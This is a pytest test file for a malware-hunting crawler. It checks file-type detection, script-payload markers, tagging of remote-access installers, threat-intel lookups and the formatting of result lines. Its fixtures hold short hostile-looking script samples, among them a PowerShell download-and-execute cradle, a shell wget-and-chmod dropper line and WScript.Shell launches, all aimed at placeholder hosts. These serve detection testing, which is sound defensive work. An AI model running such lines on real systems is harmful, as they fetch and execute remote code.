# Payload detection for each file type, with small harmless files (no malware),
# plus which seed URLs are fetched directly.
import importlib
import logging
import os
import sys

import pytest
import yaml

CRAWLER_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, CRAWLER_DIR)

from processing import payload_processing  # noqa: E402

ELF = b"\x7fELF\x02\x01\x01" + b"\x00" * 9 + b"\x02\x00\x3e\x00" + b"\x00" * 100


@pytest.fixture
def proc(tmp_path):
    with open(os.path.join(CRAWLER_DIR, "config.yml")) as f:
        cfg = yaml.safe_load(f)
    cfg["crawler"]["download_dir"] = str(tmp_path) + "/"
    cfg["crawler"]["save_payload_content"] = False
    return payload_processing.PayloadProcessing(cfg, logging.getLogger("t"))


def test_elf_is_detected(proc):
    # The config says "ELF 64"; libmagic's lowercased text says "elf 64-bit".
    assert "elf 64-bit" in proc.process("http://h.test/bins/x86", ELF)["matches"]


@pytest.mark.parametrize("described", [
    "Composite Document File V2 Document, Little Endian, Os: Windows, MSI Installer",
    "RAR archive data, v5", "7-zip archive data, version 0.4", "gzip compressed data",
    "ISO 9660 CD-ROM filesystem data", "MS Windows shortcut, Item id list present",
    "Java archive data (JAR)"])
def test_other_types_by_libmagic_text(proc, monkeypatch, described):
    monkeypatch.setattr(payload_processing.magic, "from_buffer", lambda c: described)
    assert proc.process("http://h.test/f", b"x")["matches"] == described.lower()


def test_msi_is_not_mistaken_for_office(proc, monkeypatch):
    monkeypatch.setattr(payload_processing.magic, "from_buffer",
                        lambda c: "Composite Document File V2, Name of Creating Application: Microsoft, MSI Installer")
    assert proc._kind(payload_processing.magic.from_buffer(b"").lower())[0] == "msi"


@pytest.mark.parametrize("url,body,kind", [
    ("http://h.test/a.ps1", b"$c=New-Object Net.WebClient; IEX $c.DownloadString('http://x/a')", "ps1"),
    ("http://h.test/a.js", b"var s=new ActiveXObject('WScript.Shell'); s.Run('cmd');", "js"),
    ("http://h.test/a.vbs", b"Set o = CreateObject(\"WScript.Shell\")", "vbs"),
    ("http://h.test/a.hta", b"<script>new ActiveXObject('WScript.Shell')</script>", "hta"),
    ("http://h.test/a.bat", b"@echo off\r\npowershell -w hidden -c calc", "bat"),
    ("http://h.test/x", b"#!/bin/sh\ncd /tmp; wget http://x/a; chmod +x a\n", "sh"),
])
def test_scripts_with_markers(proc, url, body, kind):
    result = proc.process(url, body)
    assert result["matches"].startswith(kind + " script (")


@pytest.mark.parametrize("url,body", [
    ("http://h.test/jquery.js", b"if(window.ActiveXObject){x=new ActiveXObject('Microsoft.XMLHTTP')}"),
    ("http://h.test/a.ps1", b"# complexity check\nWrite-Host 'hello'"),
    ("http://h.test/readme.txt", b"wget http://x/a"),  # not a script extension
    ("http://h.test/build.sh", b"#!/bin/sh\nmake all\n"),
])
def test_text_without_markers_is_not_a_payload(proc, url, body):
    assert proc.process(url, body) == {}


@pytest.fixture
def sc(monkeypatch):
    monkeypatch.chdir(CRAWLER_DIR)
    return importlib.import_module("subcrawl")


@pytest.mark.parametrize("url,expected", [
    ("http://h.test/bins/x86", True), ("http://h.test/a/setup.msi", True),
    ("http://h.test/dl.php?id=1", True), ("http://h.test/a/", False), ("http://h.test", False),
    ("http://h.test/", False)])
def test_which_seeds_name_a_file(sc, url, expected):
    assert sc.has_resource(url) is expected


def test_trim_cuts_only_the_path(sc):
    assert sc.remove_url_resource("http://arm.example.test/x/arm?a=1") == "http://arm.example.test/x/"


@pytest.mark.parametrize("described,url,content,tags", [
    ("ELF 32-bit LSB executable, ARM, EABI5 version 1 (SYSV), statically linked", "http://h.test/arm7", b"", ["elf", "arm"]),
    ("ELF 64-bit LSB executable, ARM aarch64, version 1 (SYSV)", "http://h.test/a64", b"", ["elf", "aarch64"]),
    ("ELF 32-bit MSB executable, MIPS, MIPS-I version 1 (SYSV)", "http://h.test/mips", b"", ["elf", "mips"]),
    ("ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV)", "http://h.test/i686", b"", ["elf", "x86"]),
    ("Composite Document File V2 Document, MSI Installer", "http://h.test/a.msi", b"x", ["msi"]),
    ("Composite Document File V2 Document, MSI Installer", "http://h.test/Bin/ScreenConnect.ClientSetup.msi", b"x",
     ["msi", "ScreenConnect"]),
    ("RAR archive data, v5", "http://h.test/a.rar", b"", ["rar"]),
    ("MS Windows shortcut, Item id list present", "http://h.test/a.lnk", b"", ["lnk"]),
    ("ASCII text", "http://h.test/a.ps1", b"IEX (New-Object Net.WebClient).DownloadString('x')", ["ps1"]),
    ("ASCII text", "http://h.test/a.ps1", b"Write-Host hi", None),
])
def test_tags_for_every_type(proc, described, url, content, tags):
    assert payload_processing.payload_tags(proc.cfg, url, content, described.lower()) == tags


def test_external_intel_looks_up_elf_and_returns_tags(monkeypatch, proc):
    from processing import external_intel_processing as intel
    monkeypatch.setenv("ABUSECH_AUTH_KEY", "k")
    monkeypatch.delenv("VIRUSTOTAL_API_KEY", raising=False)

    class R:
        status_code = 200

        def __init__(self, url):
            miss = "hash_not_found" if url == intel.ExternalIntelProcessing.bazaar_api_url else "no_results"
            self.text = '{"query_status": "%s"}' % miss

    monkeypatch.setattr(intel.requests, "post", lambda url, **kw: R(url))
    result = intel.ExternalIntelProcessing(proc.cfg, logging.getLogger("t")).process("http://h.test/x86", ELF)
    assert result["tags"] == ["elf", "x86-64"]
    assert "Bazaar: not found" in result["matches"]


@pytest.mark.parametrize("url,content,tags", [
    ("http://h.test/Bin/ScreenConnect.ClientSetup.msi", b"", ["ScreenConnect"]),
    ("http://h.test/a.msi", b"... AnyDesk Software GmbH ...", ["AnyDesk"]),
    ("http://h.test/a.msi", b"lateral movement", []),          # not Atera
    ("http://h.test/a.msi", b"Atera Networks", ["Atera"]),
])
def test_rmm_tags(url, content, tags):
    assert payload_processing.rmm_tags(url, content) == tags


def test_summary_line_is_complete(sc):
    results = {"PayloadProcessing": {"label": "ELF"},
               "ClamAVProcessing": {"matches": "Unix.Trojan.Gafgyt-1-0"},
               "ExternalIntelProcessing": {"matches": ["URLhaus: not found", "Bazaar: not found"]}}
    line = sc.summary_line("http://1.2.3.4/bins/bot_mips", b"x", results)
    assert line.startswith("[RESULT] NEW ELF") and "hxxp://1.2.3[.]4/bins/bot_mips" in line
    assert "ClamAV: Unix.Trojan.Gafgyt-1-0" in line and "Bazaar: not found" in line
    assert sc.summary_line("http://h.test/", b"x", {}) is None


def test_result_lines_are_coloured_by_what_they_mean(sc):
    def results(*matches, payload=True):
        r = {"ExternalIntelProcessing": {"matches": list(matches)}}
        if payload:
            r["PayloadProcessing"] = {"label": "PE file"}
        return r
    new = results("URLhaus: found", "Bazaar: not found")
    assert sc.bazaar_state(new) == "new" and sc.result_color(new) == sc.BRIGHT_RED
    assert sc.summary_line("http://h.test/a.exe", b"x", new).startswith("[RESULT] NEW PE file")
    assert sc.bazaar_state(results("Bazaar: found (Remcos)")) == "known"
    assert sc.bazaar_state(results("URLhaus: found")) == "unknown"  # Bazaar lookup failed
    assert sc.bazaar_state(results("Bazaar: not found", payload=False)) == "page"
